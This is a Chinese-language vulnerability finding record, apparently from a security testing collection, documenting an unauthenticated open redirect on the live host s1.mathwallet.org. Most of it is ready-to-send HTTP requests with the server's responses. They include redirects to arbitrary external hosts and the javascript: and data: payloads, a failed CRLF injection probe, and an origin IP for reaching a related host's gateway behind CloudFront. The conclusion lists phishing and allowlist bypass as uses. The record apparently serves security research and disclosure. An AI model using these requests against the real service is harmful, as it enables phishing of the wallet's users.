# s1.mathwallet.org /index.php/site/redirect/*?uri= — 匿名开放重定向

## 前置
- 目标：https://s1.mathwallet.org（公网可直打，阿里云 ALB → nginx/1.16.1 → PHP/7.4 ThinkPHP）。
- 无需账号、Cookie、Token、自定义请求头，浏览器 GET 即可。
- 入口是 PATH_INFO 形态，不需要此前 cloud.mathwallet.org 那条所需的 X-Rewrite-URL 头或源站直连。

## 请求（HTTP/2，串行 ≥1s）

### P1 绝对外域 URL
```
GET /index.php/site/redirect/zzq.php?uri=https%3A%2F%2Fexample.com%2Fz HTTP/2
Host: s1.mathwallet.org
User-Agent: <ARTEX_UA>
```
回显：
```
HTTP/2 302
cache-control: no-store, no-cache, must-revalidate
content-type: text/html; charset=UTF-8
location: https://example.com/z
x-powered-by: PHP/7.4.0
set-cookie: PHPSESSID=<server-random>; path=/; HttpOnly
content-length: 0
```

### P2 协议相对地址
```
GET /index.php/site/redirect/zzq.php?uri=%2F%2Fexample.com%2Fz HTTP/2
Host: s1.mathwallet.org
```
回显：`HTTP/2 302` + `location: //example.com/z`

### P3 javascript: 伪协议
```
GET /index.php/site/redirect/zzq.php?uri=javascript%3Aalert(1) HTTP/2
Host: s1.mathwallet.org
```
回显：`HTTP/2 302` + `location: javascript:alert(1)`（服务端零过滤；浏览器端是否执行未单独验证）

### P4 data: 伪协议
```
GET /index.php/site/redirect/zzq.php?uri=data%3Atext%2Fhtml%2C%3Ch1%3Ezzqmk4242%3C%2Fh1%3E HTTP/2
Host: s1.mathwallet.org
```
回显：`location: data:text/html,<h1>zzqmk4242</h1>` 原样

## 判据
- HTTP 302 且 Location 的 host == 传入 uri 的 host（不是本站）→ 成立。
- body 恒为空（content-length: 0），只看响应头。
- 参数名必须是 `uri`。

## 边界与证否
### CRLF 响应头注入：不成立
```
GET /index.php/site/redirect/zzq.php?uri=zzqmk%0d%0aX-Injected%3Azzqmk4242 HTTP/2
Host: s1.mathwallet.org
→ HTTP/2 200（无 Location，无 X-Injected）
```
只主张开放重定向，不主张响应头注入 / 响应拆分。

### 参数名否定对照
`url` / `redirect` / `callback` / `id` / `to` / `go` 全部返回 302 但 **Location 为空**；只有 `uri` 生效 → 排除误报。

## 与同族条目的区别
- 本入口在 **s1.mathwallet.org**，公网直连，PATH_INFO 直达，`uri` 接受任意 scheme（含 javascript:/data:）。
- cloud.mathwallet.org 的 `/api/site/redirect?uri=` 是另一个宿主：公网 DNS 已指向 CloudFront 停服页，必须 `--connect-to` 打源站 47.243.103.241 才能命中旧网关（见同库 mathwallet-cloud-site-redirect-open-redirect-absolute-uri）。
- 两者是同一套业务代码在不同边缘/宿主的暴露面，利用前置条件完全不同，分别记录。

## 结论
零凭据、零门槛的开放跳转，可把 mathwallet.org 用户带至任意外部页面（钓鱼落地 / 白名单绕过 / 把用户导到验证者指定的 iframe 承载页）。severity medium。